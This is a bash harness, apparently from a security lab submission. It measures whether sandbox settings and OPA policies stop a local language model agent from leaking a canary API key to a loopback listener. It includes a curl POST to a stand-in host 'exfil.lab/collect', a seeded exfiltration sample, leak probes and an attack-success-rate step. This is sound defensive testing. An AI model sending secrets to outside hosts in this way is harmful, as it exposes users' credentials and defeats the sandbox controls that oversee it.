#!/usr/bin/env bash
# Run from upstream repository root in a dedicated WSL2/Linux lab. No real credentials.
set -euo pipefail
S=submission/2A202603606
E="$S/evidence"
mkdir -p "$E"
MODEL=${MODEL:-models/Qwen3-4B-Q4_K_M.gguf}
for tool in srt opa python3 curl; do command -v "$tool" >/dev/null || { echo "Missing $tool"; exit 2; }; done
[[ -f "$MODEL" ]] || { echo "Missing model: $MODEL"; exit 2; }
[[ -f workspace/.env ]] || { echo 'Run bash lab/setup.sh first'; exit 2; }
CANARY=$(grep -oE '^LOGIX_API_KEY=LOGIX_CANARY_[a-f0-9]{16}$' workspace/.env | cut -d= -f2)
[[ -n "$CANARY" ]] || exit 2
export LOGIX_API_KEY="$CANARY"
# Refuse to run if the lab hostname resolves to anything other than IPv4 loopback.
python3 - <<'PY'
import socket
assert {x[4][0] for x in socket.getaddrinfo('exfil.lab',8099, socket.AF_INET)} == {'127.0.0.1'}
PY
cp workspace/.env workspace/.env.bak
listener_pid=''
stop_listener() { if [[ -n "$listener_pid" ]]; then kill "$listener_pid" 2>/dev/null || true; wait "$listener_pid" 2>/dev/null || true; listener_pid=''; fi; }
cleanup() { stop_listener; cp workspace/.env.bak workspace/.env; }
trap cleanup EXIT
start_listener() {
  stop_listener
  python3 lab/listener.py 8099 > "$E/$1-listener.txt" 2> "$E/$1-listener-stderr.txt" & listener_pid=$!
  sleep 1
  kill -0 "$listener_pid" || { echo 'Listener startup failed'; exit 2; }
}
record() { local name=$1; shift; local rc=0; printf 'canary=%s\ncommand:' "$CANARY" > "$E/$name.txt"; printf ' %q' "$@" >> "$E/$name.txt"; printf '\n' >> "$E/$name.txt"; "$@" >> "$E/$name.txt" 2>&1 || rc=$?; printf '\ncommand_exit=%s\n' "$rc" >> "$E/$name.txt"; }
run_model() {
  local name=$1 ticket=$2 settings=$3
  rm -f workspace/script.py workspace/out/fees.csv
  record "$name-run" python3 lab/run_lab.py --model "$MODEL" --ticket "$ticket" --settings "$settings"
  [[ ! -f workspace/script.py ]] || cp workspace/script.py "$E/$name-script.py"
  [[ ! -f workspace/out/fees.csv ]] || cp workspace/out/fees.csv "$E/$name-fees.csv"
}
printf '%s\n' "$CANARY" > "$E/canary.txt"
{ python3 --version; srt --version; opa version; uname -a; git rev-parse HEAD; } > "$E/versions.txt" 2>&1
run_model benign lab/tickets/ticket-benign.txt lab/srt.json
record part1-base bash lab/check_part1.sh lab/srt.json
for name in write envfile net; do
  cp workspace/.env.bak workspace/.env
  record "part1-open-$name" bash lab/check_part1.sh "$S/srt-open-$name.json"
done
cp workspace/.env.bak workspace/.env
bash tools/verify_controls.sh
start_listener positive
record positive curl --noproxy '*' -sS --max-time 5 -X POST http://exfil.lab:8099/collect -d ping -w '\nHTTP %{http_code}\n'
start_listener seeded
record seeded srt --settings lab/srt-allow.json -- python3 lab/samples/seeded_exfil.py
record seeded-scan python3 secrets/canary.py scan "$E/seeded-listener.txt"
# Generate 3 runs per ticket; separately collect actual listener output per run.
for ticket in 4821 4822 2A202603606; do
  for i in 1 2 3; do
    name="ticket-$ticket-$i"
    start_listener "$name-leaky"
    run_model "$name-leaky" "lab/tickets/ticket-$ticket.txt" lab/srt-leaky.json
    record "$name-leaky-scan" python3 secrets/canary.py scan "$E/$name-leaky-listener.txt"
  done
  if [[ "$ticket" != 4821 ]]; then
    name="ticket-$ticket-allow"
    start_listener "$name"
    run_model "$name" "lab/tickets/ticket-$ticket.txt" lab/srt-allow.json
    record "$name-scan" python3 secrets/canary.py scan "$E/$name-listener.txt"
  fi
done
record opa-test opa test ./policy -v
opa test ./policy --coverage --format=json > "$E/opa-coverage-result.json"
start_listener baseline-probe
python3 probes/run_probes.py "$CANARY" > "$E/baseline-probe-results.json" 2> "$E/baseline-probe-reasons.txt"
start_listener srt-probe
srt --settings lab/srt-allow.json -- python3 probes/run_probes.py "$CANARY" > "$E/srt-probe-results.json" 2> "$E/srt-probe-reasons.txt"
python3 lab/benign_check.py --settings lab/srt-allow.json > "$E/srt-task-results.json"
record srt-asr python3 probes/asr.py "$E/srt-probe-results.json" "$E/srt-task-results.json"
cmp workspace/.env workspace/.env.bak
printf 'Evidence collected. Inspect all logs; errors are not proof of blocking.\n'
